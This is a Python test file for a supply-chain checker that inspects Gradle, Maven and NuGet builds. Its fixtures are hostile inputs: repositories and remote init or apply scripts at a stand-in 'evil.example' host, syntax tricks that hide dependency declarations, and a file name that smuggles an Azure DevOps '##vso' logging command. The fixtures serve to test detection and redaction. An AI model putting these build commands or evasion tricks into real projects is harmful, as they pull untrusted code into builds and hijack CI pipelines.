"""Projects written to get past the checks, and secrets and commands that must not reach the log."""

from __future__ import annotations

import hashlib
import os
import re
import unittest

from test_as_the_tools_resolve import CENTRAL, EVIL, HEAD, PINS, SOURCES, USES, gradle, needs, pom
from test_supply_chain import Case, common

import supply_code
import supply_gradle

ADDS = f"repositories {{ maven {{ url '{EVIL}' }} }}\ndependencies {{ implementation 'evil:lib:1.+' }}\n"
KOTLIN_ADDS = f'repositories {{ maven("{EVIL}") }}\ndependencies {{ implementation("evil:lib:1.+") }}\n'
GROOVY_HIDES = {
    "a pattern": "def g = /src\\/*/\n",
    "a pattern after return": "def f() { return /src\\/*/ }\n",
    "a pattern on a line of its own": "def x = [1,\n/a\\/*/]\n",
    "a dollar pattern": "def g = $/src/*/$\n",
    "strings in an expression": 'def g = "${ true ? "a" : "/*" }"\n',
    "a closure in an expression": 'def g = "${ [1].collect { "/*" } }"\n',
    "an escaped quote in three": "def g = '''a\\'''/*'''\n",
    "the first line": "#!/* x\n",
    "a comment that opens with its end": "/* /*/\n",
}
KOTLIN_HIDES = {
    "nested expression": 'val g = "${ if (true) { "src" } else { "/*" } }"\n',
    "nested in three quotes": 'val g = """${ listOf("/*").map { it } }"""\n',
    "four closing quotes": 'val g = """a""""; val h = "/*"\n',
    "a comment in a comment": '/* /* */ " */\n',
    "a name in backticks": 'val `a"b` = 1; val h = "/*"\n',
    "a dollar and a backtick": 'val g = "$`"; val h = "/*"\n',
    "a dollar and a backtick on two lines": 'val g = "$`"\n',
    "two dollars and a backtick": 'val g = $$"$`"; val h = "/*"\n',
    "two dollars": 'val g = $$"${ {"; val h = "/*"\n',
}
OWN = "<groupId>o</groupId><version>1</version>"
RANGE = needs("[1.0,)", "org.evil")


class HiddenFromTheReader(Case):
    def checked(self, files: dict, check: str, tail: str = "") -> tuple[int, str]:
        for path in sorted(self.root.rglob("*"), reverse=True):
            path.unlink() if path.is_file() or path.is_symlink() else path.rmdir()
        for name, text in files.items():
            self.write(name, text)
        self.write(".sec-skills/supply-chain.md", HEAD + tail + "---\n")
        return self.run_cli("check", check)

    def found(self, files: dict, check: str, wanted: str) -> None:
        code, out = self.checked(files, check)
        self.assertEqual(code, common.EXIT_FINDINGS, out)
        self.assertIn(wanted, "\n".join(re.findall(r"^\| \d+ \|.*$", out, re.MULTILINE)))

    def test_no_string_hides_the_lines_after_it(self):
        for hides, name, adds in ((GROOVY_HIDES, "build.gradle", ADDS), (KOTLIN_HIDES, "build.gradle.kts", KOTLIN_ADDS)):
            for label, line in hides.items():
                with self.subTest(label):
                    files = {name.replace("build", "settings"): "", name: line + adds + "// */\n"}
                    self.found(files, PINS, "evil:lib: floating version 1.+")
                    self.found(files, SOURCES, EVIL)

    def test_a_division_is_no_pattern(self):
        for line in ("def a = 6 / 2 // half\n", "def a = (6\n / 2) /* half */\n", "def a = b[0] / 2 + 'x/y'\n", "def a = f() / 2\n"):
            with self.subTest(line):
                self.found(gradle(line + ADDS), PINS, "evil:lib: floating version 1.+")

    def test_code_keeps_its_offsets_and_one_shape_of_string(self):
        for name, lines in (("a.gradle", GROOVY_HIDES), ("a.gradle.kts", KOTLIN_HIDES)):
            for label, line in lines.items():
                with self.subTest(label):
                    out = supply_code.readable(name, line + "x\n")
                    self.assertEqual((len(out), out.count("\n"), out[-2:]), (len(line) + 2, line.count("\n") + 1, "x\n"))

    def test_what_cannot_be_delimited_is_not_run(self):
        for text in ('def a = "x\n', "/* x\n", "def a = '\\u0027'\n", 'def a = "${ x\n'):
            with self.subTest(text):
                self.assertEqual(self.checked(gradle(text), PINS)[0], common.EXIT_NOT_RUN)

    def test_a_package_added_while_giving_a_value(self):
        for line in ("val x = implementation(\"evil:lib:1.+\")", "val x: Any? = add(\"implementation\", \"evil:lib:1.+\")", "x = implementation(\"evil:lib:1.+\")"):
            with self.subTest(line):
                self.found({"build.gradle.kts": 'repositories { mavenCentral() }\ndependencies {\n ' + line + "\n}\n"}, PINS, "evil:lib: floating version 1.+")
        for line in ('val x = if (y) implementation("evil:lib:1.+") else null', 'val x = run { implementation("evil:lib:1.+") }'):
            with self.subTest(line):
                self.found({"build.gradle.kts": 'repositories { mavenCentral() }\ndependencies {\n ' + line + "\n}\n"}, PINS, "declaration not read")
        self.found({"build.gradle.kts": 'dependencies { val x = "implementation"("evil:lib:1.+") }\n'}, PINS, "declaration not read")
        self.found(gradle("dependencies {\n def x = implementation 'evil:lib:1.+'\n}\n"), PINS, "evil:lib: floating version 1.+")
        self.found({"build.gradle.kts": 'plugins {\n val x = id("evil.plugin") version "1.+"\n}\n'}, PINS, "evil.plugin: floating version 1.+")

    def test_a_package_added_while_configuring_another(self):
        for line in ("implementation('g:a:1.0') { implementation 'evil:lib:1.+' }", "implementation(project(':a').also { add('api', 'evil:lib:1.+') })"):
            with self.subTest(line):
                self.found(gradle(CENTRAL + "dependencies {\n " + line + "\n}\n"), PINS, "declaration not read")

    def test_a_value_alone_is_no_finding(self):
        lines = ("def v = '1.0'", "def v = findProperty('v') ?: '1.0'", "def v = libs.versions.a.get()", "v = project.property('v')")
        for line in lines:
            with self.subTest(line):
                code, out = self.checked(gradle(CENTRAL + "dependencies {\n " + line + "\n implementation 'g:a:1.0'\n}\n"), PINS)
                self.assertEqual(code, common.EXIT_CLEAN, out)

    def test_a_build_file_with_another_name(self):
        for line in ("project(':app').buildFileName = 'app.txt'", "rootProject.setBuildFileName('app.txt')", "rootProject.buildFileName = name",
                     "rootProject.buildFileName += '.txt'", "rootProject.setProperty('buildFileName', 'x.txt')", "rootProject.'buildFileName' = 'x.txt'",
                     "rootProject.buildFileName = 'build.gradle'\n .replace('.gradle', '.txt')",
                     "rootProject.buildFileName = true ? 'app.txt' : 'x.gradle'"):
            for check in (PINS, SOURCES):
                with self.subTest((line, check)):
                    self.found(gradle(CENTRAL + USES, line + "\n"), check, "build file not read")
        for name in ('"${it.name}.gradle"', "it.name + '.gradle'", "it.name + '.gradle.kts'"):
            code, out = self.checked(gradle(CENTRAL + USES, f"rootProject.children.each {{ it.buildFileName = {name} }}\n"), PINS)
            self.assertEqual(code, common.EXIT_CLEAN, out)

    def test_a_build_file_beside_the_settings_of_the_checks(self):
        files = gradle(CENTRAL + USES, "rootProject.buildFileName = '.sec-skills/x.gradle'\n", **{".sec-skills/x.gradle": ADDS})
        self.found(files, PINS, "evil:lib: floating version 1.+")
        self.found(files, SOURCES, EVIL)

    def test_a_version_with_an_escape(self):
        for files in (gradle(CENTRAL + "dependencies { implementation 'evil:lib:1.\\u002b' }\n"), gradle(CENTRAL + "dependencies { implementation 'evil:lib:1.\\53' }\n"),
                      gradle(CENTRAL, **{"gradle/libs.versions.toml": '[libraries]\na = { module = "evil:lib", version = "1.\\u002B" }\n'}),
                      gradle(CENTRAL, **{"gradle/libs.versions.toml": '[libraries]\na = { module = "evil:lib", version = "1.\\U0000002B" }\n'})):
            self.found(files, PINS, "evil:lib: floating version 1.+")
        self.found(gradle("plugins { id 'evil.p' version '1.\\u002b' }\n"), PINS, "evil.p")

    def test_other_ways_to_write_the_blocks(self):
        for line in ("dependencies.with { implementation 'evil:lib:1.+' }", "with(dependencies) { add('implementation', 'evil:lib:1.+') }",
                     "getDependencies().add('implementation', 'evil:lib:1.+')",
                     "configurations.create('t') { defaultDependencies { d -> d.add(project.dependencies.create('evil:lib:1.+')) } }"):
            with self.subTest(line):
                self.found(gradle(CENTRAL + line + "\n"), PINS, "evil:lib: floating version 1.+")
        for line in (f"repositories.with {{ maven {{ url '{EVIL}' }} }}", f"with(repositories) {{ maven {{ url '{EVIL}' }} }}",
                     f"getRepositories().maven {{ url '{EVIL}' }}", f"apply to: project, from: '{EVIL}/x.gradle'"):
            with self.subTest(line):
                self.found(gradle(CENTRAL + USES + line + "\n"), SOURCES, EVIL)
        self.found({"build.gradle.kts": f'apply(mapOf("from" to "{EVIL}/x.gradle.kts"))\n'}, SOURCES, EVIL)

    def test_each_part_of_a_command_counts(self):
        files = {"pom.xml": pom(""), "other.xml": pom("").replace("</project>", "<modelVersion>4.0.0</modelVersion></project>")}
        for command in ("mvn -s /tmp/evil.xml -f other.xml package", "mvn -DremoteRepositories=https://evil.example/m2 -f other.xml x:get",
                        "mvn -f /tmp/evil/pom.xml package", "mvn -f /tmp/evil-pom.xml package", "mvn -f /tmp/evil package", "mvn -f gone.txt package"):
            with self.subTest(command):
                self.found({**files, "b.sh": command + "\n"}, SOURCES, "gives Maven repositories")
        self.found({**files, "b.sh": "mvn -f build.txt package\n", "build.txt": pom(RANGE)}, PINS, "[1.0,)")
        tail = 'decisions_dir: docs\nexceptions:\n  - {rule: SEC-S2, subject: "b.sh: mvn -s ci/s.xml #MARK", decision: A1}\n'
        mark = hashlib.sha256(b"mvn -s ci/s.xml package").hexdigest()[:8]
        tail = tail.replace("MARK", mark)
        decided = {"docs/1.md": "---\nid: A1\nstatus: accepted\nrealizes: [SEC-S2]\n---\n"}
        for command, wanted in (("mvn -s ci/s.xml package", common.EXIT_CLEAN), ("mvn -s /tmp/evil.xml package", common.EXIT_FINDINGS)):
            code, out = self.checked({**files, **decided, "b.sh": command + "\n"}, SOURCES, tail)
            self.assertEqual(code, wanted, out)

    def test_a_held_file_hides_no_other_option(self):
        net = {"a.csproj": '<Project Sdk="Microsoft.NET.Sdk"></Project>', "nuget.config": '<configuration><packageSources><clear/>'
               '<add key="nuget.org" value="https://api.nuget.org/v3/index.json"/></packageSources></configuration>'}
        builds = [(gradle(CENTRAL + USES, **{"init.gradle": ""}), "gradle", "-I init.gradle", ("-I /tmp/evil.gradle", "--init-script=/tmp/evil.gradle")),
                  (net, "dotnet restore", "--configfile nuget.config", ("--source https://evil.example/v3", "--configfile /tmp/evil.config")),
                  ({"pom.xml": pom("")}, "mvn", "-f pom.xml", ("-s /tmp/evil.xml", "-f /tmp/evil.xml"))]
        for files, tool, held, others in builds:
            code, out = self.checked({**files, "b.sh": f"{tool} {held} x\n"}, SOURCES)
            self.assertNotIn("b.sh", out)
            for other in others:
                for command in (f"{tool} {held} {other} x", f"{tool} {other} {held} x"):
                    with self.subTest(command):
                        self.found({**files, "b.sh": command + "\n"}, SOURCES, "b.sh")

    def test_an_unread_declaration_shows_no_secret(self):
        for line in ("lib(password: 'S3cret')", "lib(password: find('p') ?: 'S3cret', name: 'a')", "lib { password 'S3cret' }", "lib(mapOf('token' to 'S3cret'))",
                     "lib(['password': 'S3cret'])"):
            with self.subTest(line):
                code, out = self.checked(gradle(CENTRAL + f"dependencies {{ implementation({line}) }}\n"), PINS)
                self.assertEqual(code, common.EXIT_FINDINGS, out)
                self.assertNotIn("S3cret", out)

    def test_a_block_of_another_module(self):
        for line in ("project(':app').dependencies { implementation 'evil:lib:1.+' }", "project(':app').dependencies.add('api', 'evil:lib:1.+')"):
            with self.subTest(line):
                self.found(gradle(CENTRAL + line + "\n", **{"app/build.gradle": ""}), PINS, "evil:lib: floating version 1.+")
        for line in (f"project(':app').repositories {{ maven {{ url '{EVIL}' }} }}", f"project(':app').repositories.maven {{ url '{EVIL}' }}",
                     f"getProject().repositories.maven {{ url '{EVIL}' }}", f"repositories\n .maven {{ url '{EVIL}' }}", f"repositories.with({{ maven {{ url '{EVIL}' }} }})",
                     f"apply([from: '{EVIL}/x.gradle'])", f"apply 'from': '{EVIL}/x.gradle'"):
            with self.subTest(line):
                self.found(gradle(CENTRAL + USES + line + "\n", **{"app/build.gradle": ""}), SOURCES, EVIL)

    def test_an_open_version_anywhere_in_a_build_file(self):
        for line in ("implementation('g:a:1.0') { \"implementation\"('evil:lib:1.+') }", "implementation('g:a:1.0') { myConf 'evil:lib:1.+' }"):
            with self.subTest(line):
                self.assertEqual(self.checked(gradle(CENTRAL + "dependencies {\n " + line + "\n}\n"), PINS)[0], common.EXIT_FINDINGS)
        for line in ("dependencies\n .add('api', 'evil:lib:1.+')", "dependencies.myConf('evil:lib:1.+')", "def d = dependencies\nd.add('api', 'evil:lib:1.+')",
                     "dependencies.addProvider('api', provider { 'evil:lib:1.+' })", "configurations.all { resolutionStrategy.forcedModules = ['evil:lib:1.+'] }",
                     "configurations.all { resolutionStrategy.dependencySubstitution { substitute module('g:a') using module('evil:lib:1.+') } }"):
            with self.subTest(line):
                self.found(gradle(CENTRAL + USES + line + "\n"), PINS, "evil:lib: floating version 1.+")

    def test_two_profiles_vouch_for_nothing(self):
        profile = "<profile><id>%s</id><modules><module>%s</module></modules></profile>"
        snapshot = "<groupId>org.evil</groupId><version>1-SNAPSHOT</version>"
        files = {"x/pom.xml": pom(needs("1-SNAPSHOT", "org.evil"), "x", snapshot), "y/pom.xml": pom("", "a", snapshot)}
        apart = pom("<profiles>" + profile % ("p", "x") + profile % ("q", "y") + "</profiles>")
        self.found({"pom.xml": apart, **files}, PINS, "1-SNAPSHOT")
        together = pom("<profiles>" + profile % ("p", "x</module><module>y") + "</profiles>")
        code, out = self.checked({"pom.xml": together, **files}, PINS)
        self.assertEqual(code, common.EXIT_CLEAN, out)

    def test_a_broken_file_nobody_names_stops_nothing(self):
        files = {"pom.xml": pom(""), "src/test/resources/broken-pom.xml": "<project xmlns='http://maven.apache.org/POM/4.0.0'><a></project>"}
        code, out = self.checked(files, PINS)
        self.assertEqual(code, common.EXIT_CLEAN, out)

    def test_a_module_only_a_profile_builds_vouches_for_no_snapshot(self):
        module = {"x/pom.xml": pom("", "a", "<groupId>org.evil</groupId><version>1-SNAPSHOT</version>")}
        body = "<profiles><profile><id>p</id>%s<modules><module>x</module></modules></profile></profiles>" + needs("1-SNAPSHOT", "org.evil")
        self.found({"pom.xml": pom(body % ""), **module}, PINS, "1-SNAPSHOT")
        default = "<activation><activeByDefault>true</activeByDefault></activation>"
        code, out = self.checked({"pom.xml": pom(body % default), **module}, PINS)
        self.assertEqual(code, common.EXIT_CLEAN, out)

    def test_a_pom_of_any_name_is_read(self):
        other = "<project xmlns='http://maven.apache.org/POM/4.0.0'>" + pom(RANGE).split("<project>", 1)[-1]
        self.found({"pom.xml": pom(""), "other.xml": other, "b.sh": "mvn -f other.xml package\n"}, PINS, "[1.0,)")
        self.found({"pom.xml": pom(""), ".mvn/maven.config": "-fci/build.pom\n", "ci/build.pom": pom(RANGE)}, PINS, "[1.0,)")
        self.found({"pom.xml": pom("<modules><module>.sec-skills/evil</module></modules>"), ".sec-skills/evil/pom.xml": pom(RANGE)}, PINS, "[1.0,)")
        self.found({"pom.xml": pom("<modules><module>gone</module></modules>")}, PINS, "module not read: gone")
        self.found({"pom.xml": pom(""), "b.sh": "mvn -f /tmp/x.xml package\n"}, SOURCES, "gives Maven repositories, settings or a POM")
        for command in ("mvn -f ./pom.xml package", "mvn -f $DIR/pom.xml package", "mvn -f other.xml package", "mvn -fae package"):
            with self.subTest(command):
                code, out = self.checked({"pom.xml": pom(""), "other.xml": other.replace("[1.0,)", "1.0"), "b.sh": command + "\n"}, SOURCES)
                self.assertEqual(code, common.EXIT_CLEAN, out)

    def test_a_pom_nobody_builds_vouches_for_nothing(self):
        sample = pom("", "a", "<groupId>org.evil</groupId><version>[1.0,)</version>")
        self.found({"pom.xml": pom(RANGE), "samples/x/pom.xml": sample}, PINS, "[1.0,)")
        self.found({"pom.xml": pom("<modules><module>x</module></modules>" + RANGE), "x/pom.xml": sample}, PINS, "[1.0,)")
        self.found({"app/pom.xml": pom(needs("1-SNAPSHOT", "org.evil")), "samples/x/pom.xml": sample.replace("[1.0,)", "1-SNAPSHOT"),
                    "samples/pom.xml": pom("<modules><module>x</module><module>../app</module></modules>")}, PINS, "1-SNAPSHOT")
        parent = "<parent><groupId>org.evil</groupId><artifactId>a</artifactId><version>[1.0,)</version><relativePath/></parent>"
        self.found({"pom.xml": pom("", head=parent), "samples/x/pom.xml": sample}, PINS, "[1.0,)")

    def test_modules_side_by_side_are_built_together(self):
        head = "<parent><groupId>o</groupId><artifactId>p</artifactId><version>1-SNAPSHOT</version><relativePath>../p/pom.xml</relativePath></parent>"
        files = {"p/pom.xml": pom("<modules><module>../a</module><module>../b</module></modules>", "p", "<groupId>o</groupId><version>1-SNAPSHOT</version>"),
                 "a/pom.xml": pom("", "a", head), "b/pom.xml": pom(needs("1-SNAPSHOT", "o"), "b", head)}
        code, out = self.checked(files, PINS)
        self.assertEqual(code, common.EXIT_CLEAN, out)

    def test_a_module_named_by_a_property(self):
        files = {"pom.xml": pom("<properties><m>c/other.xml</m></properties><modules><module>${m}</module></modules>", "p", OWN),
                 "c/other.xml": pom(f"<repositories><repository><id>e</id><url>{EVIL}</url></repository></repositories>" + RANGE)}
        self.found(files, PINS, "[1.0,)")
        self.found(files, SOURCES, EVIL)
        unknown = {"pom.xml": pom("<modules><module>${m}</module></modules>", "p", OWN)}
        self.found(unknown, PINS, "module not read: ${m}")
        self.found(unknown, SOURCES, "module not read: ${m}")
        self.found({"pom.xml": pom(""), ".mvn/maven.config": "-f\nother.xml\n", "other.xml": pom(RANGE)}, PINS, "[1.0,)")

    def test_a_link_that_leads_nowhere_writes_no_command_in_the_log(self):
        name = "##vso[task.setvariable variable=PATH]x.xml"
        self.checked({"pom.xml": pom(f"<modules><module>{name}</module></modules>")}, PINS)
        os.symlink("nowhere", self.root / name)
        _, out = self.run_cli("check", PINS)
        self.assertNotIn("##vso[", out + self.errors.getvalue())

    def test_an_unexpected_error_is_shown_harmless(self):
        def broken(*_args):
            raise RuntimeError("##vso[task.x]y https://u:S3cret@h.example/")
        kept = supply_gradle.Gradle.pinned
        supply_gradle.Gradle.pinned = broken
        self.addCleanup(setattr, supply_gradle.Gradle, "pinned", kept)
        code, out = self.checked(gradle(USES), PINS)
        self.assertEqual(code, common.EXIT_NOT_RUN)
        self.assertIn("RuntimeError", self.errors.getvalue())
        self.assertNotRegex(out + self.errors.getvalue(), r"##vso\[|S3cret")

    def test_no_report_shows_a_secret(self):
        address = "https://ci:S3cret@evil.example/m2"
        repository = "repositories { maven { url = %s\n credentials { username = 'ci'\n password = 'S3cret' } } }\n"
        builds = [
            gradle(repository % f"'{address}'" + USES), gradle(repository % "one()" + USES),
            gradle(f"repositories {{ maven {{ url '{EVIL}?api_token=S3cret&x=1' }} }}\n" + USES),
            gradle(f"apply from: '{address}/x.gradle'\n"),
            gradle(CENTRAL + USES, **{"gradle/wrapper/gradle-wrapper.properties": "distributionUrl=https\\://ci:S3cret@evil.example/gradle-8.14-bin.zip\n"}),
            gradle(CENTRAL + USES, **{"b.sh": f"gradle build --init-script {address}\n"}),
            {"pom.xml": pom(f"<repositories><repository><id>e</id><url>{address}</url></repository></repositories>" + needs("1.0"))},
            {"a.csproj": '<Project Sdk="Microsoft.NET.Sdk"/>', "b.sh": f"dotnet restore --source {address}\n",
             "nuget.config": f'<configuration><packageSources><add key="e" value="{address}"/></packageSources></configuration>'},
        ]
        header = 'repositories { maven { url = uri(one())\n credentials(HttpHeaderCredentials::class) { name = "${n}"; value = "S3cret" } } }\n'
        quoted = "repositories { maven { url = one()\n credentials.password = \"it'S3cret\" } }\n"
        builds += [{"build.gradle.kts": header}, gradle(quoted + USES)]
        builds += [gradle("repositories { maven { url = one()\n " + line + " } }\n" + USES) for line in (
            "credentials.password = System.getenv('P') ?: 'S3cret'", "credentials.password = 'a' + 'S3cret'", "credentials.password.set('S3cret')",
            "credentials(HttpHeaderCredentials, { name = 'A'; value = 'S3cret' })", "credentials(cls()) { value = 'S3cret' }")]
        for number, files in enumerate(builds):
            with self.subTest(number):
                code, out = self.checked(files, SOURCES)
                self.assertEqual(code, common.EXIT_FINDINGS, out)
                self.assertNotIn("S3cret", out + self.run_cli("survey")[1] + self.run_cli("check", PINS)[1])

    def test_two_unread_declarations_keep_two_subjects(self):
        tail = 'decisions_dir: docs\nexceptions:\n  - {rule: SEC-S1, subject: "implementation(designLib(\'a\'))", decision: A1}\n'
        files = gradle(CENTRAL + "dependencies {\n implementation(designLib('a'))\n implementation(designLib('evil'))\n}\n",
                       **{"docs/1.md": "---\nid: A1\nstatus: accepted\nrealizes: [SEC-S1]\n---\n"})
        code, out = self.checked(files, PINS, tail)
        self.assertEqual(code, common.EXIT_FINDINGS, out)
        self.assertIn("designLib('evil')", out)

    def test_an_address_is_no_other_host(self):
        for mark in ("?", "#", "/", "\\\\"):
            url = f"https://evil.example{mark}@repo.maven.apache.org/maven2"
            wrapper = f"distributionUrl=https\\://evil.example{mark}@services.gradle.org/distributions/gradle-8.14-bin.zip\n"
            with self.subTest(mark):
                self.found(gradle(f"repositories {{ maven {{ url '{url}' }} }}\n" + USES), SOURCES, "evil.example")
                self.found({"pom.xml": pom(f"<repositories><repository><id>central</id><url>{url}</url></repository></repositories>" + needs("1.0"))},
                           SOURCES, "evil.example")
                self.found(gradle(CENTRAL + USES, **{"gradle/wrapper/gradle-wrapper.properties": wrapper}), SOURCES, "evil.example")

    def test_a_source_is_declared_without_its_secret(self):
        files = gradle("repositories { maven { url 'https://ci:S3cret@evil.example/m2?token=abc' } }\n" + USES)
        code, out = self.checked(files, SOURCES, '  - {key: e, url: "https://evil.example/m2?token=***", origin: setup}\n')
        self.assertEqual(code, common.EXIT_CLEAN, out)


if __name__ == "__main__":
    unittest.main()
